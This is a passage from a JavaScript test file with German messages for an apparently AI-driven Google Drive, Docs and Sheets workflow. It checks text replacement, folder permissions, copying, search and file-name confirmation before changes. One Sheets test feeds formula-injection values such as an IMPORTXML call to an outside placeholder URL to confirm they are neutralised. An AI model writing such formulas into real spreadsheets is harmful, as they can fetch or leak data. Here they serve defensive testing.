    { table: { tableRows: [row("Vorbereitung", "900 €"), row("Tage à 1.700 €", "3.400 €"), row("Gesamtpreis", "5.100\u00a0€")] } }] }, footers: { a: { content: [P("Stand 2026\n")] } } },
    childTabs: [{ documentTab: { body: { content: [P("Anhang\n")] } } }] }] };
  const ev = walk(rep([{ old: "900 €", new: "1.000 €" }]), file);
  assert.equal(ev.route, "docreplace");
  assert.match(ev.url, new RegExp("documents/" + FILE + "\\?includeTabsContent=true&fields=revisionId%2Ctabs$"));
  const go = (list, res = { statusCode: 200, body }) => { const pl = rep(list); assert.equal(pl.route, "list", pl.error); return run("Doc", "Plan Doc Replace", [res], { Plan: [pl], Evaluate: [ev] })[0]; };
  const ok = go([{ old: "900 €", new: "1.000 €" }, { old: "5.100 €", new: "5.200 €", count: 2 }]);
  assert.equal(ok.route, "ok", ok.error);
  assert.match(ok.url, new RegExp("documents/" + FILE + ":batchUpdate$"));
  assert.deepEqual(ok.body.writeControl, { requiredRevisionId: "REV7" });
  assert.equal(ok.expected, 3);
  assert.deepEqual(ok.body.requests.map((x) => [x.replaceAllText.containsText.text, x.replaceAllText.replaceText, x.replaceAllText.containsText.matchCase]),
    [["900 €", "1.000 €", true], ["5.100 €", "5.200 €", true], ["5.100\u00a0€", "5.200 €", true]], "über Textabschnitte hinweg, geschütztes Leerzeichen gefunden");
  assert.equal(go([{ old: "31\\. Januar", new: "28. Februar" }]).body.requests[0].replaceAllText.containsText.text, "31. Januar", "Maskierung aus read aufgelöst");
  assert.equal(go([{ old: "Preis", new: "Kosten" }]).route, "ok", "Inhaltsverzeichnis zählt nicht");
  assert.equal(go([{ old: "Anhang", new: "Anlage" }, { old: "Stand 2026", new: "Stand 2027" }]).route, "ok", "weitere Tabs und Fußzeilen");
  assert.equal(go([{ old: "$&(", new: "x" }]).ok, false, "Sonderzeichen sind Text");
  // Alles oder nichts.
  const no = go([{ old: "900 €", new: "1.000 €" }, { old: "5.100 €", new: "5.200 €" }]);
  assert.equal(no.route, "failed"); assert.match(no.error, /^Nichts geändert\. Änderung 2: „5\.100 €“ kommt 2-mal vor, erwartet 1/);
  assert.match(go([{ old: "gibt es nicht", new: "x" }]).error, /steht nicht im Dokument/);
  assert.match(go([{ old: "Bildtext", new: "x" }]).error, /steht nicht/, "nicht über Bilder hinweg");
  assert.match(go([{ old: "Bild", new: "x" }], { statusCode: 403, body: { error: { message: "Google Docs API has not been used in project 1 before or it is disabled." } } }).error, /Docs API.*aktivieren/);
  // Eingaben und Rechte.
  for (const bad of ["", "[]", "kein JSON", [{ old: "", new: "x" }], [{ old: "a" }]]) assert.match(rep(bad).error, /JSON-Array/);
  assert.match(rep([{ old: "a", new: "b", count: 0 }]).error, /count/);
  assert.match(rep([{ old: "a\nb", new: "c" }]).error, /aus einem Absatz/);
  assert.match(rep([{ old: "a", new: "**b**" }]).error, /ohne Markdown-Zeichen/);
  assert.match(walk(rep([{ old: "a", new: "b" }]), [f("Angebot", DOC, ["FOLDER_MARKETING_00000001"], { id: FILE })]).error, /darf ich nur lesen/);
  assert.match(walk(rep([{ old: "a", new: "b" }]), [f("Angebot", SHEET, ["FOLDER_BELEGE_0000000001"], { id: FILE })]).error, /kein Google Doc/);
  // Ergebnis: Google bestätigt die Zahl der geänderten Stellen.
  const res = (r) => run("Doc", "Format Write", [r], { Plan: [rep([{ old: "a", new: "b" }])], Evaluate: [ev], "Plan Doc Replace": [ok] })[0];
  assert.deepEqual([res({ statusCode: 200, body: { replies: [1, 1, 1].map((n) => ({ replaceAllText: { occurrencesChanged: n } })) } })].map((x) => [x.ok, x.changed, x.id]), [[true, 3, FILE]]);
  assert.match(res({ statusCode: 200, body: { replies: [{ replaceAllText: {} }] } }).error, /0 von 3 Stellen/);
  assert.match(res({ statusCode: 400, body: { error: { message: "The required revision ID does not match." } } }).error, /gerade von jemand anderem geändert.*ändern/);
  const w = wf("Doc");
  assert.deepEqual(w.connections["Plan Doc Replace"].main[0][0].node, "Doc Append OK?");
  assert.equal(w.connections["Route File"].main.length, w.nodes.find((n) => n.name === "Route File").parameters.rules.values.length, "jede Route verbunden");
});

test("Datei-Uploads: vorher immer ein Google-Aufruf ohne Datei, damit ein abgelaufener Zugang erneuert ist", () => {
  const { nodes, connections } = wf("Drive");
  const isGoogle = (n) => n.parameters.nodeCredentialType === "googleOAuth2Api", byName = Object.fromEntries(nodes.map((n) => [n.name, n]));
  // Alle Wege vom Start: Wer einen Upload mit Datei erreicht, war vorher bei Google.
  const reached = new Set(), seen = new Set(), stack = [["Start", false]];
  while (stack.length) {
    const [name, warm] = stack.pop(), key = name + warm;
    if (seen.has(key)) continue; seen.add(key);
    const n = byName[name];
    if (n.parameters.contentType === "binaryData") { reached.add(name); assert.ok(warm, name + " ohne vorherigen Google-Aufruf"); }
    for (const o of connections[name]?.main ?? []) for (const x of o) stack.push([x.node, warm || isGoogle(n)]);
  }
  assert.deepEqual([...reached].sort(), ["Google Image Upload", "Google Upload File"]);
  const about = /drive\/v3\/about\?fields=kind$/;
  assert.match(plan({ tool: "Google_Drive", action: "save", assetId: "asset:" + ASSET, ablage: "Belege" }).url, about);
  const create = plan({ tool: "Google_Drive_Doc", action: "create", title: "T", content: "x" });
  assert.match(run("Drive", "Plan Images", [{ html: `<img src="asset:${ASSET}">` }], { Plan: [create], Configuration: [cfg] })[0].url, about);
});

test("Sheets: Datum wird ein echtes Datum, alles andere bleibt Text oder Zahl, nie eine Formel", () => {
  const cells = (row) => plan({ tool: "Google_Drive_Sheet", action: "append_rows", fileId: FILE, fileName: "x", rows: JSON.stringify([row]) }).rows[0];
  assert.deepEqual(cells(["2026-12-20", "2024-02-29"]), ["2026-12-20", "2024-02-29"]);
  assert.deepEqual(cells(["2026-02-30", "2026-13-01", "20.12.2026", "2026-12-20 x", " 2026-12-20", "0026-12-20"]).every((x) => x.startsWith("'")), true, "ungültiges oder anderes Format bleibt Text");
  assert.deepEqual(cells(['=IMPORTXML("http://x";"//a")', "+1", "-1", "@x", "007", "1-2", "'=1+1"]), ["'=IMPORTXML(\"http://x\";\"//a\")", "'+1", "'-1", "'@x", "'007", "'1-2", "''=1+1"]);
  assert.deepEqual(cells([12.5, 0.19, true, null, ""]), [12.5, 0.19, true, null, ""]);
  assert.ok(!JSON.stringify(p).includes("valueInputOption=RAW"));
});

test("Sheets anhängen: unter der Kopfzeile in leere formatierte Zeilen, sonst einfügen, nie Vorhandenes überschreiben", () => {
  const sheet = [f("Belege 2026", SHEET, ["FOLDER_BELEGE_0000000001"], { id: FILE })];
  const ev = (range, n = 1) => walk(plan({ tool: "Google_Drive_Sheet", action: "append_rows", fileId: FILE, fileName: "Belege 2026", range, rows: JSON.stringify(Array(n).fill(["x"])) }), sheet);
  const mode = (e, res) => run("Sheet", "Plan Append", [res], { Evaluate: [e] })[0].url.split("insertDataOption=")[1];
  const got = (values) => ({ statusCode: 200, body: { ...(values ? { values } : {}) } });
  const e = ev("Ausgaben!A1", 2);
  assert.equal(decodeURIComponent(e.url.match(/values\/([^?]+)/)[1]), "'Ausgaben'!1:3", "genau die Zeilen, die beschrieben würden");
  assert.match(e.appendUrl, /values\/Ausgaben(!|%21)A1:append/);
  assert.equal(mode(e, got([["Datum", "Betrag"]])), "OVERWRITE");
  assert.equal(mode(e, got([["Datum"], [], ["", ""]])), "OVERWRITE", "leere Zellen zählen nicht");
  assert.equal(mode(e, got([["Datum"], ["2026-12-01"]])), "INSERT_ROWS", "schon Daten: Format der letzten Zeile");
  assert.equal(mode(e, got([["Datum"], [], ["Zweite Tabelle"]])), "INSERT_ROWS", "nichts darunter überschreiben");
  assert.equal(mode(e, got([[], ["Kopf in Zeile 2"]])), "INSERT_ROWS");
  assert.equal(mode(e, got()), "INSERT_ROWS", "leeres Blatt wie bisher");
  assert.equal(mode(e, { statusCode: 400, body: {} }), "INSERT_ROWS", "Lesen fehlgeschlagen");
  assert.equal(mode(e, { error: { message: "timeout" } }), "INSERT_ROWS");
  for (const [range, tab, top] of [["", "1:2", true], ["Juli", "'Juli'!1:2", true], ["'Mein Blatt'!A1:L1", "'Mein Blatt'!1:2", true], ["Rob's!A:L", "'Rob''s'!1:2", true], ["A1:F50", "1:2", true], ["Juli!D10", "'Juli'!1:2", false], ["AB1", "1:2", false], ["Juli!A10", "'Juli'!1:2", false]]) {
    const x = ev(range); assert.deepEqual([decodeURIComponent(x.url.match(/values\/([^?]+)/)[1]), x.atTop], [tab, top], range);
    assert.equal(mode(x, got([["Kopf"]])), top ? "OVERWRITE" : "INSERT_ROWS", range);
  }
  const c = wf("Sheet").connections;
  assert.deepEqual([c["Google Head Rows"].main[0][0].node, c["Plan Append"].main[0][0].node], ["Plan Append", "Google Append Rows"]);
  assert.equal(node("Sheet", "Google Head Rows").parameters.method, "GET");
});

test("Suche in einem Ordner: nur direkter Inhalt, Treffer nennen ihren Ordner", () => {
  const month = "DEZ_000000000000000000001";
  const pl = plan({ tool: "Google_Drive", action: "search", folderId: "https://drive.google.com/drive/folders/" + month });
  assert.equal(decodeURIComponent(pl.url.match(/q=([^&]+)/)[1]), "trashed=false and '" + month + "' in parents");
  assert.match(pl.url, /orderBy=folder,name/);
  const both = plan({ tool: "Google_Drive", action: "search", folderId: month, query: "Beleg" });
  assert.equal(decodeURIComponent(both.url.match(/q=([^&]+)/)[1]), "trashed=false and '" + month + "' in parents and (name contains 'Beleg' or fullText contains 'Beleg')");
  assert.match(plan({ tool: "Google_Drive", action: "search", folderId: "kurz" }).error, /folderId ungültig/);
  assert.deepEqual(walk(pl, [f("Ausgaben", FOLDER, [month])]).files.map((x) => [x.name, x.type, x.folderId]), [["Ausgaben", "Ordner", month]]);
  assert.match(walk(plan({ tool: "Google_Drive", action: "search", folderId: "PRIVAT_0000000000000000001" }), [f("geheim", DOC, ["PRIVAT_0000000000000000001"])]).message, /Keine passenden Dateien/, "fremder Ordner liefert nichts");
});

test("Kopieren: Vorlage in einen Ordner oder eine Ablage, Quelle nur lesbar genügt, Ziel braucht Schreibrecht", () => {
  const src = (parents, mime = SHEET) => f("Vorlage", mime, parents, { id: FILE });
  const month = { id: "DEZ_000000000000000000001", name: "12 Dezember", mimeType: FOLDER, parents: ["Y2026_00000000000000000001"] };
  const pl = (over = {}) => plan({ tool: "Google_Drive", action: "copy", fileId: FILE, fileName: "Vorlage", name: "Buchhaltung_2026-12", folderId: month.id, folderName: "12 Dezember", ...over });
  const items = run("Drive", "Plan", [], { Start: [{ action: "copy", fileId: FILE, fileName: "Vorlage", name: "K", folderId: month.id, xforce: xforce() }], Configuration: [{ ...cfg, tool: "Google_Drive" }], "Read Links": links });
  assert.equal(items.length, 2, "Datei und Zielordner werden geprüft");
  const ok = walkMany(pl(), [src(["FOLDER_MARKETING_00000001"]), month]);
  assert.deepEqual([ok.route, ok.body, ok.file.ablage], ["folder", { name: "Buchhaltung_2026-12", parents: [month.id] }, "Belege"]);
  assert.match(ok.url, new RegExp("files/" + FILE + "/copy\\?supportsAllDrives=true"));
  const direct = walk(pl({ folderId: "", ablage: "Belege" }), [src(["FOLDER_BELEGE_0000000001"])]);
  assert.deepEqual(direct.body.parents, ["FOLDER_BELEGE_0000000001"], "gleicher Ordner erlaubt");
  assert.match(pl({ name: "" }).error, /Name der Kopie/);
  assert.match(pl({ folderId: "", ablage: "Marketing" }).error, /nur lesen/);
  assert.match(walkMany(pl(), [src(["FOLDER_BELEGE_0000000001"]), { ...month, parents: ["FOLDER_MARKETING_00000001"] }]).error, /darf ich nichts kopieren/);
  assert.match(walkMany(pl(), [src(["FOLDER_BELEGE_0000000001"]), { ...month, parents: ["PRIVAT_0000000000000000001"] }]).error, /Ziel liegt in keiner/);
  assert.match(walkMany(pl(), [src(["PRIVAT_0000000000000000001"]), month]).error, /in keiner meiner Ablagen/, "nichts von außerhalb hereinkopieren");
  assert.match(walkMany(pl(), [src(["FOLDER_BELEGE_0000000001"], FOLDER), month]).error, /Ordner kann ich nicht kopieren/);
  assert.match(walkMany(pl({ fileName: "Andere" }), [src(["FOLDER_BELEGE_0000000001"]), month]).error, /passt nicht zur ID/);
  assert.match(walkMany(pl({ folderName: "11 November" }), [src(["FOLDER_BELEGE_0000000001"]), month]).error, /folderName „11 November“ passt nicht/);
  const done = run("Drive", "Format Write", [{ statusCode: 200, body: { id: "NEU", name: "Buchhaltung_2026-12", webViewLink: "https://x" } }], { Plan: [pl()], Evaluate: [ok] })[0];
  assert.deepEqual([done.ok, done.id, done.message], [true, "NEU", "Kopie angelegt; das Original ist unverändert."]);
  assert.equal(p.tools[0].effect.map.copy, "internal");
});

test("Freigabekarte: Namen im Klartext, und nur der echte Name bei Google zählt", () => {
  const doc = (name = "Gate-Test 2") => [{ ...f("x", FOLDER, ["FOLDER_BELEGE_0000000001"], { id: FILE }), name }];
  const del = (fileName) => walk(plan({ tool: "Google_Drive", action: "delete", fileId: FILE, ...(fileName ? { fileName } : {}) }), doc());
  assert.deepEqual(del("Gate-Test 2").body, { trashed: true });
  assert.deepEqual(del(" gate-test  2 ").body, { trashed: true }, "Leerzeichen und Groß-/Kleinschreibung egal");
  assert.match(del("Alte Entwürfe").error, /„Alte Entwürfe“ passt nicht zur ID: Sie gehört zu „Gate-Test 2“\. Nichts ausgeführt/);
  assert.match(del().error, /fileName fehlt: Sie gehört zu „Gate-Test 2“/, "ohne Namen keine Änderung");
  // Außerhalb der Ablagen: Name nur prüfen, wenn er genannt ist (bei einem Link aus einer Nachricht oft unbekannt).
  const out = (extra) => walk(plan({ tool: "Google_Drive", action: "read_outside", fileId: FILE, ...extra }), [f("Vertrag", DOC, ["PRIVAT_0000000000000000001"], { id: FILE })]);
  assert.equal(out({}).route, "export");
  assert.match(out({ fileName: "Einladung" }).error, /passt nicht zur ID/);
  // Zielordner: eigener Name, bei einer Ablage auch ihr Name in der Zuordnung.
  const sub = (folderName, folder) => walk(plan({ tool: "Google_Drive", action: "folder_create", name: "Neu", folderId: folder.id, ...(folderName ? { folderName } : {}) }), [folder]);
  const y = { id: "Y2026_00000000000000000001", name: "2026", mimeType: FOLDER, parents: ["FOLDER_BELEGE_0000000001"] };
  assert.equal(sub("2026", y).route, "folder");
  assert.match(sub("2025", y).error, /folderName „2025“ passt nicht/);
  assert.match(sub("", y).error, /folderName fehlt/);
  assert.equal(sub("Belege", { id: "FOLDER_BELEGE_0000000001", name: "Belege Firma 2026", mimeType: FOLDER, parents: ["ROOT"] }).route, "folder");
  const mv = plan({ tool: "Google_Drive", action: "move", fileId: FILE, fileName: "Gate-Test 2", folderId: y.id, folderName: "Privat" });
  assert.match(walkMany(mv, [doc()[0], y]).error, /folderName „Privat“ passt nicht/);
  // Karte: Satz je Aktion, Name zuerst, ID am Ende; jede Aktion mit Freigabe hat einen Satz.
  for (const t of p.tools) {
    const { action, fields } = t.display;
    assert.equal(fields[0].path, "fileName", t.name);
    assert.ok(fields.findIndex((x) => x.path === "fileId") > fields.findIndex((x) => x.path === "ablage"), t.name);
    assert.deepEqual(Object.keys(action.map).sort(), Object.keys(t.effect.map).filter((a) => t.effect.map[a] !== "read").sort(), t.name);
    for (const x of fields) assert.ok(t.params.some((q) => q.name === x.path), t.name + " " + x.path);
  }
  assert.equal(p.tools[0].display.action.map.delete, "eine Datei oder einen Ordner in den Papierkorb verschieben");
});
